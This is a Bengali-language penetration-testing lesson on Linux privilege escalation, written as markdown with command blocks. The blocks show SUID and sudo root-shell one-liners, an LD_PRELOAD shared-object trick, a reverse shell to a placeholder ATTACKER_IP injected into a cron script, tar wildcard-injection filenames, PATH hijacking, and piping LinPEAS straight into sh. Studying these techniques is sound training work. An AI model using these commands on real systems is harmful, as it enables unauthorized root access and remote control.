# ক্লাস ২৫: Linux Privilege Escalation 🐧⬆️

## 📌 এই ক্লাসে যা শিখবেন

- Linux PrivEsc মেথডলজি
- SUID/SGID Exploitation
- Sudo Misconfiguration
- Kernel Exploits
- Cron Job Exploitation
- PATH Hijacking
- অটোমেটেড এনিউমারেশন টুলস

---

## ১. প্রাথমিক Enumeration

```bash
# কে আমি?
whoami && id
hostname
cat /etc/os-release
uname -a

# Sudo privileges
sudo -l

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Writable files/dirs
find / -writable -type d 2>/dev/null
find / -writable -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.d/
crontab -l

# Interesting files
cat /etc/passwd
cat /etc/shadow  # readable?
ls -la /home/
find / -name "*.txt" -o -name "*.conf" -o -name "*.bak" 2>/dev/null

# Network
netstat -tulnp
ss -tulnp
```

---

## ২. SUID Exploitation

```bash
# SUID files খুঁজুন
find / -perm -u=s -type f 2>/dev/null

# GTFOBins চেক করুন! (gtfobins.github.io)
# যদি find SUID হয়:
find . -exec /bin/sh -p \; -quit

# যদি python SUID হয়:
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# যদি vim SUID হয়:
vim -c ':!/bin/sh'

# যদি bash SUID হয়:
/bin/bash -p

# যদি nmap (old) SUID হয়:
nmap --interactive
!sh
```

---

## ৩. Sudo Misconfiguration

```bash
# চেক করুন
sudo -l

# যদি sudo vim পাওয়া যায়:
sudo vim -c ':!/bin/bash'

# যদি sudo find:
sudo find / -exec /bin/bash \; -quit

# যদি sudo python3:
sudo python3 -c 'import os; os.system("/bin/bash")'

# যদি sudo env:
sudo env /bin/bash

# যদি sudo awk:
sudo awk 'BEGIN {system("/bin/bash")}'

# LD_PRELOAD (যদি env_keep += LD_PRELOAD দেখেন):
# malicious.c তৈরি:
# #include <stdio.h>
# #include <stdlib.h>
# void _init() { setuid(0); setgid(0); system("/bin/bash"); }
# gcc -fPIC -shared -o /tmp/pe.so malicious.c -nostartfiles
# sudo LD_PRELOAD=/tmp/pe.so <any_allowed_command>
```

---

## ৪. Kernel Exploit

```bash
# Kernel version
uname -r
cat /proc/version

# Exploit খুঁজুন
searchsploit linux kernel <version>

# বিখ্যাত Kernel Exploits:
# Dirty COW (CVE-2016-5195) → Linux < 4.8.3
# Dirty Pipe (CVE-2022-0847) → Linux 5.8+
# PwnKit (CVE-2021-4034) → pkexec
```

---

## ৫. Cron Job Exploitation

```bash
# Cron jobs দেখুন
cat /etc/crontab
ls -la /etc/cron.*
crontab -l

# যদি cron script writable হয়:
echo '/bin/bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' >> /path/to/cron_script.sh

# Wildcard injection (tar):
# যদি cron: tar cf /backup/backup.tar *
echo "" > "/tmp/--checkpoint=1"
echo "" > "/tmp/--checkpoint-action=exec=sh shell.sh"
```

---

## ৬. PATH Hijacking

```bash
# যদি কোনো script relative path ব্যবহার করে:
# script.sh: service apache2 restart (service full path নেই)

# PATH এ writable directory যোগ করুন
export PATH=/tmp:$PATH

# নকল binary তৈরি
echo '/bin/bash -p' > /tmp/service
chmod +x /tmp/service

# Script রান করুন → root shell!
```

---

## ৭. অটোমেটেড টুলস

```bash
# LinPEAS (সবচেয়ে জনপ্রিয়!)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# LinEnum
./LinEnum.sh

# linux-exploit-suggester
./linux-exploit-suggester.sh

# pspy — cron ও process monitoring
./pspy64
```

---

## ✅ চেকলিস্ট

- [ ] Linux PrivEsc enumeration করতে পারি
- [ ] SUID exploitation বুঝি ও GTFOBins ব্যবহার করি
- [ ] Sudo misconfiguration exploit করতে পারি
- [ ] Cron job ও PATH hijacking বুঝি
- [ ] LinPEAS চালাতে পারি

---

[⬅️ আগের ক্লাস](class-24.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ২৬ — Windows Privilege Escalation](class-26.md)
